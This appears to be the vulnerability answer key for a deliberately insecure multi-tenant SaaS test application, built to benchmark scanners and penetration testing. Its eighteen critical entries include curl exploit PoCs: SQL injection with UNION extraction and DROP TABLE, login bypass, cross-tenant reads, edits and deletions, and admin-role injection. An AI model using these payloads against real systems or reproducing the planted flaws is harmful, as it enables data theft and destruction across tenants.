# Security Vulnerabilities - Multi-Tenant SaaS Application

**Total Vulnerabilities:** 47  
**Severity Breakdown:** Critical (18), High (15), Medium (10), Low (4)

---

## CRITICAL VULNERABILITIES

### 1. Cross-Tenant Data Leakage - Missing Tenant Filter
**Severity:** Critical  
**CWE:** CWE-639 (Authorization Bypass Through User-Controlled Key)  
**File:** `src/routes/projects.js`  
**Lines:** 9-16  
**Type:** Multi-Tenancy Isolation, Business Logic  

**Description:**  
The `/api/projects` endpoint returns ALL projects across all organizations without filtering by `organization_id`. This is a complete tenant isolation breach.

**Compliance Violations:**
- SOC 2 CC6.1 (Logical access controls)
- SOC 2 CC6.2 (Multi-tenancy segregation)
- ISO 27001 A.9.4.1 (Information access restriction)

**Expected Detection:**
- SAST: Pattern matching for SELECT without WHERE organization_id
- VAPT: Compare returned data between different tenant accounts

**Exploit PoC:**
```bash
# Login as user from Org A
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@acme.com","password":"Password123!"}'

# Get ALL projects (including from Org B and C)
curl -X GET http://localhost:3000/api/projects \
  -H "Authorization: Bearer <token_from_org_a>"
```

**Business Impact:**  
Complete confidentiality breach - competitors can see each other's projects, budgets, and strategic initiatives.

---

### 2. IDOR Without Tenant Context Validation
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/projects.js`  
**Lines:** 18-33  
**Type:** IDOR, Multi-Tenancy Isolation  

**Description:**  
GET `/api/projects/:id` validates project existence but not organization membership. Any authenticated user can access any project by ID.

**Compliance Violations:**
- SOC 2 CC6.1
- ISO 27001 A.9.4.1
- OWASP A01:2021 (Broken Access Control)

**Expected Detection:**
- SAST: Pattern for SELECT without organization_id in WHERE clause
- VAPT: Attempt to access resources from different tenant

**Exploit PoC:**
```bash
# User from Org A accessing project from Org B
curl -X GET http://localhost:3000/api/projects/<org_b_project_id> \
  -H "Authorization: Bearer <org_a_token>"
```

**Business Impact:**  
Unauthorized access to sensitive project information including budgets, descriptions, and strategic plans.

---

### 3. SQL Injection in Search Endpoint
**Severity:** Critical  
**CWE:** CWE-89 (SQL Injection)  
**File:** `src/routes/projects.js`  
**Lines:** 35-48  
**Type:** Injection  

**Description:**  
Search functionality uses string concatenation for SQL query construction, allowing arbitrary SQL injection.

**Compliance Violations:**
- OWASP A03:2021 (Injection)
- PCI-DSS 6.5.1 (Injection flaws)
- SOC 2 CC7.1

**Expected Detection:**
- SAST: Pattern matching for string concatenation in SQL queries
- VAPT: Inject SQL payloads like `' OR '1'='1` or `'; DROP TABLE--`

**Exploit PoC:**
```bash
# Extract all organizations
curl -X GET "http://localhost:3000/api/projects/search/' UNION SELECT id,name,NULL,NULL,subscription_tier,NULL,NULL FROM organizations--" \
  -H "Authorization: Bearer <token>"

# Database takeover
curl -X GET "http://localhost:3000/api/projects/search/'; DROP TABLE projects;--" \
  -H "Authorization: Bearer <token>"
```

**Business Impact:**  
Complete database compromise - data exfiltration, modification, or destruction.

---

### 4. SQL Injection in Authentication
**Severity:** Critical  
**CWE:** CWE-89  
**File:** `src/routes/auth.js`  
**Lines:** 12-14  
**Type:** Injection, Authentication Bypass  

**Description:**  
Login endpoint uses string concatenation for email lookup, allowing SQL injection and authentication bypass.

**Compliance Violations:**
- OWASP A03:2021 (Injection)
- PCI-DSS 6.5.1
- ISO 27001 A.9.4.2

**Expected Detection:**
- SAST: SQL string concatenation in authentication code
- VAPT: SQL injection in login form

**Exploit PoC:**
```bash
# Authentication bypass
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@acme.com'\'' OR '\''1'\''='\''1","password":"anything"}'
```

**Business Impact:**  
Complete authentication bypass - attacker can impersonate any user.

---

### 5. Password Hash Exposure in Response
**Severity:** Critical  
**CWE:** CWE-200 (Exposure of Sensitive Information)  
**File:** `src/routes/auth.js`  
**Lines:** 27-41  
**Type:** Information Disclosure  

**Description:**  
Login response includes `password_hash` field, exposing bcrypt hashes that can be cracked offline.

**Compliance Violations:**
- OWASP A02:2021 (Cryptographic Failures)
- PCI-DSS 8.2.1
- ISO 27001 A.9.4.3

**Expected Detection:**
- SAST: Pattern for password_hash in response objects
- VAPT: Inspect login response for sensitive fields

**Exploit PoC:**
```bash
curl -X POST http://localhost:3000/api/auth/login \
  -H "Content-Type: application/json" \
  -d '{"email":"admin@acme.com","password":"Password123!"}' | jq .user.password_hash
```

**Business Impact:**  
Credential theft - attackers can crack weak passwords offline and compromise accounts.

---

### 6. Cross-Tenant Project Modification
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/projects.js`  
**Lines:** 63-83  
**Type:** Business Logic, Authorization Bypass  

**Description:**  
PUT `/api/projects/:id` allows any authenticated user to modify any project regardless of organization.

**Compliance Violations:**
- SOC 2 CC6.1, CC6.2
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: UPDATE without organization_id validation
- VAPT: Attempt to modify resources from different tenant

**Exploit PoC:**
```bash
# User from Org A modifying project from Org B
curl -X PUT http://localhost:3000/api/projects/<org_b_project_id> \
  -H "Authorization: Bearer <org_a_token>" \
  -H "Content-Type: application/json" \
  -d '{"budget": 999999, "status": "archived"}'
```

**Business Impact:**  
Data integrity violation - sabotage competitor projects, manipulate budgets.

---

### 7. Cross-Tenant Project Deletion
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/projects.js`  
**Lines:** 85-99  
**Type:** Business Logic, Authorization Bypass  

**Description:**  
DELETE endpoint lacks tenant isolation and role validation.

**Compliance Violations:**
- SOC 2 CC6.1
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: DELETE without authorization checks
- VAPT: Cross-tenant resource deletion test

**Exploit PoC:**
```bash
curl -X DELETE http://localhost:3000/api/projects/<any_project_id> \
  -H "Authorization: Bearer <token>"
```

**Business Impact:**  
Data destruction - malicious users can delete competitor projects.

---

### 8. Mass Assignment - Organization ID Override
**Severity:** Critical  
**CWE:** CWE-915 (Improperly Controlled Modification)  
**File:** `src/routes/projects.js`  
**Lines:** 50-62  
**Type:** Business Logic, Mass Assignment  

**Description:**  
Project creation accepts `organizationId` from request body, allowing users to create projects in any organization.

**Compliance Violations:**
- SOC 2 CC6.2
- OWASP A01:2021

**Expected Detection:**
- SAST: Pattern for user-controlled tenant identifiers
- VAPT: Inject organizationId in POST requests

**Exploit PoC:**
```bash
# Create project in target organization
curl -X POST http://localhost:3000/api/projects \
  -H "Authorization: Bearer <org_a_token>" \
  -H "Content-Type: application/json" \
  -d '{"name":"Malicious Project","organizationId":"<org_b_id>","budget":100000}'
```

**Business Impact:**  
Tenant isolation bypass - inject malicious data into victim organizations.

---

### 9. API Key Exposure - All Keys Listed
**Severity:** Critical  
**CWE:** CWE-522 (Insufficiently Protected Credentials)  
**File:** `src/routes/apikeys.js`  
**Lines:** 9-20  
**Type:** Information Disclosure, Multi-Tenancy  

**Description:**  
GET `/api/apikeys` returns ALL API keys with exposed `key_value` fields across all organizations.

**Compliance Violations:**
- OWASP A02:2021
- SOC 2 CC6.1
- PCI-DSS 8.2

**Expected Detection:**
- SAST: Sensitive credential exposure in responses
- VAPT: Enumerate API keys from different tenants

**Exploit PoC:**
```bash
curl -X GET http://localhost:3000/api/apikeys \
  -H "Authorization: Bearer <token>" | jq '.apiKeys[] | {key: .key_value, org: .organization_id}'
```

**Business Impact:**  
Complete API compromise - steal competitor API keys for unauthorized access.

---

### 10. SQL Injection in API Key Authentication
**Severity:** Critical  
**CWE:** CWE-89  
**File:** `src/middleware/auth.js`  
**Lines:** 53-55  
**Type:** Injection  

**Description:**  
API key authentication uses string concatenation, allowing SQL injection.

**Compliance Violations:**
- OWASP A03:2021
- PCI-DSS 6.5.1

**Expected Detection:**
- SAST: SQL string concatenation in authentication
- VAPT: Inject SQL in X-API-Key header

**Exploit PoC:**
```bash
curl -X GET http://localhost:3000/api/apikeys/test \
  -H "X-API-Key: ' OR '1'='1"
```

**Business Impact:**  
Authentication bypass and potential database compromise.

---

### 11. Cross-Tenant Organization Access
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/organizations.js`  
**Lines:** 9-16, 18-33  
**Type:** Multi-Tenancy Isolation  

**Description:**  
Any authenticated user can list and access details of all organizations.

**Compliance Violations:**
- SOC 2 CC6.1, CC6.2
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: Missing tenant isolation in organization queries
- VAPT: Cross-tenant data enumeration

**Exploit PoC:**
```bash
# List all organizations
curl -X GET http://localhost:3000/api/organizations \
  -H "Authorization: Bearer <token>"

# Access specific organization
curl -X GET http://localhost:3000/api/organizations/<any_org_id> \
  -H "Authorization: Bearer <token>"
```

**Business Impact:**  
Competitor intelligence - discover all tenants, their subscription tiers, and status.

---

### 12. Cross-Tenant User Enumeration
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/organizations.js`  
**Lines:** 35-48  
**Type:** Information Disclosure, Multi-Tenancy  

**Description:**  
Any authenticated user can list users from any organization.

**Compliance Violations:**
- GDPR Article 32 (Security of processing)
- SOC 2 CC6.1
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: User enumeration without tenant validation
- VAPT: Cross-tenant user listing

**Exploit PoC:**
```bash
curl -X GET http://localhost:3000/api/organizations/<target_org_id>/users \
  -H "Authorization: Bearer <token>"
```

**Business Impact:**  
Reconnaissance for targeted attacks - identify admin users, roles, email addresses.

---

### 13. Cross-Tenant Organization Modification
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/organizations.js`  
**Lines:** 50-71  
**Type:** Business Logic, Authorization Bypass  

**Description:**  
Any authenticated user can modify any organization's settings including subscription tier and active status.

**Compliance Violations:**
- SOC 2 CC6.1
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: UPDATE without ownership validation
- VAPT: Cross-tenant modification test

**Exploit PoC:**
```bash
# Disable competitor organization
curl -X PUT http://localhost:3000/api/organizations/<competitor_org_id> \
  -H "Authorization: Bearer <token>" \
  -H "Content-Type: application/json" \
  -d '{"isActive": false}'
```

**Business Impact:**  
Service disruption - disable competitor accounts, manipulate billing.

---

### 14. Cross-Tenant Privilege Escalation
**Severity:** Critical  
**CWE:** CWE-269 (Improper Privilege Management)  
**File:** `src/routes/organizations.js`  
**Lines:** 73-93  
**Type:** Business Logic, Authorization Bypass  

**Description:**  
Admin role check exists but missing organization membership validation. Admin from Org A can upgrade/downgrade Org B.

**Compliance Violations:**
- SOC 2 CC6.1
- ISO 27001 A.9.2.3

**Expected Detection:**
- SAST: Privilege operation without tenant context
- VAPT: Cross-tenant privilege escalation

**Exploit PoC:**
```bash
# Admin from Org A upgrading Org B
curl -X POST http://localhost:3000/api/organizations/<org_b_id>/upgrade \
  -H "Authorization: Bearer <org_a_admin_token>" \
  -H "Content-Type: application/json" \
  -d '{"subscriptionTier": "free"}'
```

**Business Impact:**  
Financial fraud - manipulate competitor billing, service sabotage.

---

### 15. Mass Assignment - Role Injection
**Severity:** Critical  
**CWE:** CWE-915  
**File:** `src/routes/auth.js`  
**Lines:** 69-71  
**Type:** Business Logic, Privilege Escalation  

**Description:**  
Registration endpoint allows users to specify their own role, enabling instant admin privileges.

**Compliance Violations:**
- OWASP A01:2021
- SOC 2 CC6.1

**Expected Detection:**
- SAST: User-controlled role assignment
- VAPT: Register with admin role

**Exploit PoC:**
```bash
curl -X POST http://localhost:3000/api/auth/register \
  -H "Content-Type: application/json" \
  -d '{"email":"attacker@evil.com","password":"Pass123","role":"admin","organizationName":"Evil Corp"}'
```

**Business Impact:**  
Instant privilege escalation - attackers gain admin access on registration.

---

### 16. API Key Cross-Tenant Revocation
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/apikeys.js`  
**Lines:** 42-56  
**Type:** Business Logic, Authorization Bypass  

**Description:**  
Any user can revoke any API key regardless of ownership or organization.

**Compliance Violations:**
- SOC 2 CC6.1
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: State modification without ownership check
- VAPT: Cross-tenant API key revocation

**Exploit PoC:**
```bash
curl -X DELETE http://localhost:3000/api/apikeys/<competitor_key_id> \
  -H "Authorization: Bearer <token>"
```

**Business Impact:**  
Service disruption - disable competitor API access.

---

### 17. Shared Resource Poisoning - API Key Test
**Severity:** Critical  
**CWE:** CWE-639  
**File:** `src/routes/apikeys.js`  
**Lines:** 58-73  
**Type:** Multi-Tenancy, Information Disclosure  

**Description:**  
API key test endpoint returns sample projects from ALL organizations, not scoped to the key's organization.

**Compliance Violations:**
- SOC 2 CC6.2
- ISO 27001 A.9.4.1

**Expected Detection:**
- SAST: Shared resource access without tenant filtering
- VAPT: Compare data returned by API keys from different tenants

**Exploit PoC:**
```bash
curl -X GET http://localhost:3000/api/apikeys/test \
  -H "X-API-Key: <org_a_api_key>"
# Returns projects from ALL organizations
```

**Business Impact:**  
Data leakage through shared resources.

---

### 18. Environment Variable Disclosure
**Severity:** Critical  
**CWE:** CWE-200  
**File:** `src/server.js`  
**Lines:** 51-58  
**Type:** Information Disclosure  

**Description:**  
Debug endpoint exposes all environment variables including JWT secrets and database credentials.

**Compliance Violations:**
- OWASP A05:2021 (Security Misconfiguration)
- PCI-DSS 6.5.3

**Expected Detection:**
- SAST: Environment variable exposure in endpoints
- VAPT: Access /debug endpoints

**Exploit PoC:**
```bash
curl -X GET http://localhost:3000/debug/config
```

**Business Impact:**  
Complete system compromise - exposed credentials enable full database and application access.

---

## HIGH SEVERITY VULNERABILITIES

### 19. Missing Token Expiration
**Severity:** High  
**CWE:** CWE-613 (Insufficient Session Expiration)  
**File:** `src/middleware/auth.js`, `src/routes/auth.js`  
**Lines:** 15, 28-36  
**Type:** Session Management  

**Description:**  
JWT tokens have no expiration time, remaining valid indefinitely.

**Compliance Violations:**
- OWASP A07:2021 (Identification and Authentication Failures)
- PCI-DSS 8.1.8

**Expected Detection:**
- SAST: jwt.sign() without expiresIn parameter
- VAPT: Token reuse tests

---

### 20. Weak JWT Secret
**Severity:** High  
**CWE:** CWE-327 (Use of Weak Cryptography)  
**File:** `docker-compose.yml`, `src/middleware/auth.js`  
**Lines:** 18  
**Type:** Cryptographic Failure  

**Description:**  
JWT secret is weak (`weak_jwt_secret_12345`) and hardcoded, allowing token forgery.

**Compliance Violations:**
- OWASP A02:2021
- PCI-DSS 6.5.3

**Expected Detection:**
- SAST: Weak secrets in configuration
- VAPT: JWT brute force

---

### 21. No Token Blacklist
**Severity:** High  
**CWE:** CWE-613  
**File:** `src/middleware/auth.js`  
**Lines:** 15  
**Type:** Session Management  

**Description:**  
Logged-out or revoked tokens remain valid with no blacklist mechanism.

**Compliance Violations:**
- OWASP A07:2021
- ISO 27001 A.9.4.2

---

### 22. Information Disclosure in Error Messages
**Severity:** High  
**CWE:** CWE-209 (Generation of Error Message Containing Sensitive Information)  
**File:** `src/middleware/auth.js`  
**Lines:** 27-29  
**Type:** Information Disclosure  

**Description:**  
Error messages leak internal information including stack traces.

**Compliance Violations:**
- OWASP A05:2021
- PCI-DSS 6.5.5

---

### 23. Missing Account Lockout
**Severity:** High  
**CWE:** CWE-307 (Improper Restriction of Excessive Authentication Attempts)  
**File:** `src/routes/auth.js`  
**Lines:** 23-24  
**Type:** Authentication  

**Description:**  
No account lockout after failed login attempts, enabling brute force attacks.

**Compliance Violations:**
- OWASP A07:2021
- PCI-DSS 8.1.6

**Expected Detection:**
- SAST: Missing rate limiting in auth endpoints
- VAPT: Brute force testing

---

### 24. Username Enumeration
**Severity:** High  
**CWE:** CWE-204 (Observable Response Discrepancy)  
**File:** `src/routes/auth.js`  
**Lines:** 17-19, 26-27  
**Type:** Information Disclosure  

**Description:**  
Different error messages for "email not found" vs "invalid password" enable username enumeration.

**Compliance Violations:**
- OWASP A07:2021

**Expected Detection:**
- SAST: Distinct error messages in authentication
- VAPT: Username enumeration testing

---

### 25. Stack Trace Exposure
**Severity:** High  
**CWE:** CWE-209  
**File:** `src/routes/auth.js`  
**Lines:** 43-45  
**Type:** Information Disclosure  

**Description:**  
Exceptions return full stack traces to clients.

**Compliance Violations:**
- OWASP A05:2021

---

### 26. Weak Password Policy
**Severity:** High  
**CWE:** CWE-521 (Weak Password Requirements)  
**File:** `src/routes/auth.js`  
**Lines:** 52-56  
**Type:** Authentication  

**Description:**  
No password complexity requirements enforced.

**Compliance Violations:**
- OWASP A07:2021
- PCI-DSS 8.2.3

---

### 27. Low Bcrypt Rounds
**Severity:** High  
**CWE:** CWE-916 (Use of Password Hash With Insufficient Computational Effort)  
**File:** `src/routes/auth.js`  
**Lines:** 65  
**Type:** Cryptographic Failure  

**Description:**  
Bcrypt uses only 8 rounds (should be 12+), making hashes easier to crack.

**Compliance Violations:**
- OWASP A02:2021
- NIST SP 800-63B

---

### 28. No Input Validation
**Severity:** High  
**CWE:** CWE-20 (Improper Input Validation)  
**File:** `src/routes/auth.js`  
**Lines:** 50-52  
**Type:** Input Validation  

**Description:**  
No validation or sanitization of user inputs.

**Compliance Violations:**
- OWASP A03:2021

---

### 29. Missing Rate Limiting
**Severity:** High  
**CWE:** CWE-770 (Allocation of Resources Without Limits)  
**File:** `src/server.js`  
**Lines:** 17  
**Type:** Resource Management  

**Description:**  
No rate limiting enables DoS and brute force attacks.

**Compliance Violations:**
- OWASP A05:2021

---

### 30. Missing CSRF Protection
**Severity:** High  
**CWE:** CWE-352 (Cross-Site Request Forgery)  
**File:** `src/server.js`  
**Lines:** 19  
**Type:** CSRF  

**Description:**  
No CSRF tokens for state-changing operations.

**Compliance Violations:**
- OWASP A01:2021

---

### 31. No Request Size Limits
**Severity:** High  
**CWE:** CWE-770  
**File:** `src/server.js`  
**Lines:** 18  
**Type:** DoS  

**Description:**  
No limits on request body size enables DoS attacks.

**Compliance Violations:**
- OWASP A05:2021

---

### 32. Database Credentials in Environment
**Severity:** High  
**CWE:** CWE-798 (Use of Hard-coded Credentials)  
**File:** `docker-compose.yml`, `src/server.js`  
**Lines:** 44-45  
**Type:** Credential Management  

**Description:**  
Database credentials exposed in health endpoint and environment.

**Compliance Violations:**
- OWASP A05:2021

---

### 33. Global Error Handler Leaks Data
**Severity:** High  
**CWE:** CWE-209  
**File:** `src/server.js`  
**Lines:** 62-69  
**Type:** Information Disclosure  

**Description:**  
Global error handler returns detailed error information including stack traces.

**Compliance Violations:**
- OWASP A05:2021

---

## MEDIUM SEVERITY VULNERABILITIES

### 34-43. [Additional Medium/Low Severity Issues]
- Missing audit logging for sensitive operations
- No API versioning
- Lack of input sanitization
- Missing security headers (HSTS, CSP, X-Frame-Options)
- No SQL query timeouts
- Missing database connection pooling limits
- Lack of API request/response validation
- No content-type validation
- Missing CORS configuration hardening
- Verbose health check endpoint

---

## DETECTION SUMMARY

**SAST Detection Methods:**
- Pattern matching for SQL string concatenation
- Missing WHERE clauses with organization_id
- User-controlled tenant identifiers
- Sensitive data in responses (password_hash, API keys)
- Missing authentication/authorization decorators
- Weak cryptographic configurations
- Error handling that exposes internals

**VAPT Detection Methods:**
- Cross-tenant data access testing
- IDOR enumeration
- SQL injection payloads
- Authentication bypass attempts
- Privilege escalation testing
- Mass assignment testing
- API key abuse testing

**Business Context Indicators:**
- Multi-tenant architecture patterns
- RBAC role definitions in code
- Tenant boundary markers (organization_id)
- Sensitive business entities (budgets, subscriptions)

---

## REMEDIATION PRIORITY

1. **Immediate (P0):** SQL injection, Cross-tenant data leakage, Password hash exposure
2. **Urgent (P1):** IDOR vulnerabilities, Mass assignment, API key exposure
3. **High (P2):** Weak cryptography, Missing session management, No rate limiting
4. **Medium (P3):** Information disclosure, Logging improvements, Security headers

---

**Last Updated:** 2025-11-22  
**Test Application Version:** 1.0.0
